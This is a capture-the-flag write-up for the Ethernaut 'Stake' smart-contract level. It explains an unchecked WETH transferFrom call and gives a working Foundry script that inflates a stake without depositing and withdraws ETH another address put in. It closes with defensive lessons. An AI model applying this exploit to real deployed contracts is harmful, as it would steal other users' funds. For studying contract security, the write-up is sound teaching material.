# Ethernaut — Stake

## Objective

Drain the Stake contract by satisfying all four conditions simultaneously:

- The Stake contract's ETH balance must be greater than 0
- `totalStaked` must be greater than the Stake contract's ETH balance
- You must be a staker
- Your staked balance must be 0

---

## Vulnerability

`StakeWETH` checks your WETH allowance before transferring, but updates `totalStaked` and `UserStake[msg.sender]` **before** the actual `transferFrom` call. More importantly, the return value of `transferFrom` is never checked — it uses a low-level `.call` that silently catches the revert and returns `false`.

This means you can inflate your `UserStake` and `totalStaked` without ever transferring a single token, as long as you have a sufficient allowance set.

```solidity
totalStaked += amount;              // inflated before transfer
UserStake[msg.sender] += amount;    // inflated before transfer
(bool transfered, ) = WETH.call(abi.encodeWithSelector(0x23b872dd, ...));
// transfered is never checked
Stakers[msg.sender] = true;
return transfered;
```

---

## Solution

The key insight is that `StakeETH` must be called from a **separate address** so that real ETH enters the contract without being part of your own `UserStake`. This leaves ETH behind in the contract after you drain your own balance.

### Steps

1. **Deploy a helper contract** funded with `0.003 ETH` and have it call `StakeETH`. This ETH is now in the contract under the helper's `UserStake`, not yours.

2. **Approve** the Stake contract to spend `0.002 WETH` on your behalf. You don't need to actually hold any WETH — the allowance just needs to pass the `require` check.

3. **Call `StakeWETH(0.002 ether)`**. The allowance check passes, `totalStaked` and `UserStake[you]` are inflated by `0.002 ETH`, but `transferFrom` fails silently because you hold no WETH. You are now marked as a staker.

4. **Call `Unstake(0.002 ether)`**. The contract pays you `0.002 ETH` out of the helper's deposit, leaving `0.001 ETH` in the contract. Your `UserStake` is now 0.

### Final State

| Condition | Value |
|---|---|
| Contract ETH balance | `0.001 ETH` > 0 ✓ |
| `totalStaked` | `0.003 ETH` > `0.001 ETH` ✓ |
| `Stakers[you]` | `true` ✓ |
| `UserStake[you]` | `0` ✓ |

---

## Code

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IStake {
    function StakeETH() external payable;
    function StakeWETH(uint256 amount) external returns (bool);
    function Unstake(uint256 amount) external returns (bool);
}

interface IWETH {
    function approve(address spender, uint256 amount) external returns (bool);
}

contract ETHStaker {
    constructor() payable {}

    function stake(address stakeAddress) external {
        IStake(stakeAddress).StakeETH{value: address(this).balance}();
    }
}

contract SolveStake is Script {
    address stakeAddress = vm.envAddress("STAKE_ADDRESS");
    address wethAddress  = vm.envAddress("WETH_ADDRESS");

    function run() external {
        vm.startBroadcast();

        ETHStaker helper = new ETHStaker{value: 0.003 ether}();
        helper.stake(stakeAddress);

        IWETH(wethAddress).approve(stakeAddress, 0.002 ether);
        IStake(stakeAddress).StakeWETH(0.002 ether);
        IStake(stakeAddress).Unstake(0.002 ether);

        vm.stopBroadcast();
    }
}
```

---

## Key Takeaways

- Always check the return value of ERC-20 `transfer` and `transferFrom`. Use OpenZeppelin's `SafeERC20` to handle tokens that revert on failure as well as tokens that return `false`.
- Never update state before confirming that an external call succeeded — follow the checks-effects-interactions pattern.
- An ERC-20 allowance only proves intent, not ability. A user can approve an amount they don't hold.